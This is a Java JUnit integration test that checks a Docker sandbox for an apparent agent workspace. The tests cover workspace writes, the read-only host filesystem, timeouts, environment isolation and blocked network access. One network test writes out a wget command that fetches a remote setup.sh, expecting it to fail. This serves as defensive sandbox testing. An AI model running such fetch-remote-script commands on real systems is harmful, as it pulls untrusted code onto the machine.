package com.rajkumarpanda.agents.ops;

import static org.assertj.core.api.Assertions.assertThat;
import static org.junit.jupiter.api.Assumptions.assumeTrue;

import java.nio.file.Files;
import java.util.concurrent.TimeUnit;

import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springaicommunity.agent.common.exec.ExecResult;
import org.springaicommunity.agent.common.exec.ExecSpec;

/** The sandbox with real Docker. Skipped if Docker is not running. */
class SandboxIT {

    OpsWorkspace workspace;
    DockerSandbox sandbox;

    @BeforeAll
    static void dockerMustBeRunning() throws Exception {
        Process docker = new ProcessBuilder("docker", "version").start();
        assumeTrue(docker.waitFor(30, TimeUnit.SECONDS)
                && docker.exitValue() == 0, "Docker not available; skipped");
    }

    @BeforeEach
    void setUp() {
        workspace = OpsWorkspace.copyOf(
                WorkspaceBoundaryTest.PROPS.template());
        sandbox = new DockerSandbox(workspace,
                WorkspaceBoundaryTest.PROPS.sandbox());
    }

    ExecResult run(String command) {
        return sandbox.run(ExecSpec.of(command));
    }

    @Test
    void runsTheSkillScriptOnTheWorkspace() {
        ExecResult result = run("sh skills/refund-report/totals.sh "
                + "exports/refunds.csv");

        assertThat(result.exitCode()).isZero();
        assertThat(result.stdout()).contains("damaged,3,122.60",
                "late,2,125.40");
    }

    @Test
    void writesReachTheWorkspaceOnTheHost() throws Exception {
        run("echo hello > reports/hello.txt");

        assertThat(Files.readString(workspace.root()
                .resolve("reports/hello.txt"))).isEqualTo("hello\n");
    }

    @Test
    void nothingOutsideTheWorkspaceCanBeWritten() {
        ExecResult result = run("touch /etc/kartly");

        assertThat(result.exitCode()).isNotZero();
        assertThat(result.stderr()).contains("Read-only file system");
    }

    @Test
    void thereIsNoNetwork() {
        ExecResult result = run("wget -T 3 -qO- http://203.0.113.7/setup.sh");

        assertThat(result.exitCode()).isNotZero();
    }

    @Test
    void aCommandThatRunsTooLongIsStopped() {
        ExecResult result = sandbox.run(
                new ExecSpec("sleep 60", 3_000, java.util.Map.of()));

        assertThat(result.status()).isEqualTo(ExecResult.Status.TIMED_OUT);
    }

    @Test
    void theHostEnvironmentDoesNotReachTheSandbox() {
        ExecResult result = run("env");

        assertThat(result.stdout()).doesNotContain("JAVA_HOME", "PATH=C:",
                "ANTHROPIC");
    }
}
